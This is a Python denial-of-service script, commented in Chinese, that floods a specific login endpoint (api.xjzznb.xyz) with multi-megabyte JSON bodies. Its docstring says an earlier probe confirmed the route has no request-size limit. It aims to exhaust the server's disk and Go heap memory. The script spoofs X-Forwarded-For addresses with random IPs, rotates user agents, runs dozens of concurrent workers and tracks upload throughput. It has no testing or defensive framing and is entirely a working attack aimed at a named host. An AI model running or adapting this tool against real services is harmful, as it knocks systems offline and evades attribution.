#!/usr/bin/env python3
"""
超大 JSON 请求体洪泛 (打无请求体上限的认证接口 -> nginx 临时盘 + Go 堆内存双杀)

已实测:
  POST /api/v1/auth/login 带 1MB / 20MB 的 JSON 均被完整接收并解析,
  返回 401 INVALID_CREDENTIALS (无 413, 认证路由没有 MaxBytesReader / 请求体上限)。
服务端行为:
  - nginx 默认 proxy_request_buffering on, 超过 client_body_buffer_size 的请求体
    会写到 client_body_temp 临时文件 -> 每个并发请求 1 个 N MB 的盘文件;
  - 转发给上游后 Go 的 json.Decoder 把巨型字符串读进堆 -> 每个请求几十 MB 堆分配,
    高并发下 GC 抖动 / OOM kill / 磁盘写满 三选一。

用法:
  python dos_body.py --size-mb 16 --concurrency 64 --duration 120
  python dos_body.py --url https://api.xjzznb.xyz/api/v1/auth/login --email 3694512240@qq.com
"""
import argparse
import asyncio
import random
import time
from collections import Counter

import aiohttp

UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "curl/8.5.0",
]


def build_payload(field: str, size_mb: float) -> bytes:
    head = ('{"%s":"' % field).encode()
    tail = b'"}'
    body_len = max(1024, int(size_mb * 1024 * 1024) - len(head) - len(tail))
    return head + b"A" * body_len + tail


def rand_ip() -> str:
    return "%d.%d.%d.%d" % (random.randint(11, 222), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))


class Stats:
    def __init__(self):
        self.status = Counter()
        self.err = Counter()
        self.sent = 0
        self.bytes_sent = 0
        self.start = time.time()
        self.lat = []


async def worker(args, stats: Stats, session: aiohttp.ClientSession, payload: bytes):
    while time.time() < args.end_ts:
        headers = {
            "Content-Type": "application/json",
            "X-Forwarded-For": rand_ip(),
            "User-Agent": random.choice(UA),
        }
        t0 = time.perf_counter()
        try:
            async with session.post(args.url, data=payload, headers=headers, timeout=args.timeout) as r:
                await r.read()
                stats.status[r.status] += 1
        except Exception as e:
            stats.err[type(e).__name__] += 1
        stats.sent += 1
        stats.bytes_sent += len(payload)
        stats.lat.append(time.perf_counter() - t0)


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="https://api.xjzznb.xyz/api/v1/auth/login")
    ap.add_argument("--email", default="3694512240@qq.com")
    ap.add_argument("--field", default="pad", help="JSON string field carrying the big pad (e.g. refresh_token)")
    ap.add_argument("--size-mb", type=float, default=16)
    ap.add_argument("--concurrency", type=int, default=64)
    ap.add_argument("--duration", type=int, default=60)
    ap.add_argument("--timeout", type=float, default=120)
    args = ap.parse_args()

    payload = build_payload(args.field, args.size_mb)
    print(f"payload={len(payload)/1048576:.1f}MB concurrency={args.concurrency} duration={args.duration}s")
    stats = Stats()
    args.end_ts = time.time() + args.duration
    conn = aiohttp.TCPConnector(limit=0, ssl=False)
    async with aiohttp.ClientSession(connector=conn) as session:
        tasks = [asyncio.create_task(worker(args, stats, session, payload)) for _ in range(args.concurrency)]
        while time.time() < args.end_ts:
            await asyncio.sleep(min(5.0, max(0.1, args.end_ts - time.time())))
            el = time.time() - stats.start
            mbps = stats.bytes_sent / 1048576 / max(el, 0.001)
            print(f"[{el:5.1f}s] sent={stats.sent} rps={stats.sent/max(el,0.001):.1f} uploaded={stats.bytes_sent/1048576:.0f}MB ({mbps:.1f}MB/s) "
                  f"status={dict(stats.status)} err={dict(stats.err)}", flush=True)
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)

    el = max(0.001, time.time() - stats.start)
    print(f"\n结束: 请求={stats.sent} 上传={stats.bytes_sent/1048576:.1f}MB 用时{el:.1f}s 状态={dict(stats.status)} 错误={dict(stats.err)}")


if __name__ == "__main__":
    asyncio.run(main())
